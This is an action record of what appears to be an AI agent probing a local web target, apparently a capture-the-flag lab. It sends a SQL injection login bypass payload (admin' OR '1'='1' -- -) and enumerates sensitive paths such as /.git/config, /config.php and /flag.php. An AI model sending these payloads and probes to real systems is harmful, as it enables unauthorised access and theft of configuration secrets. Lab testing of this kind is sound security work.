# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_sqli_bypass","params":{"form":{"password":"x","username":"admin' OR '1'='1' -- -"},"method":"POST","timeout":10,"url":"http://127.0.0.1:33003/login.php"},"reason":"测试登录表单 SQL 注入绕过","tool_name":"do_http_request"},{"identifier":"enum_common_paths","params":{"fuzztag":true,"max-body-size":600,"max-requests":6,"timeout":10,"url":"http://127.0.0.1:33003{{params(path)}}","variables":{"path":["/robots.txt","/flag.php","/admin.php","/.git/config","/config.php","/dashboard.php"]}},"reason":"枚举常见敏感/files路径","tool_name":"do_http_request"}],"identifier":"probe_login_and_paths"}
```

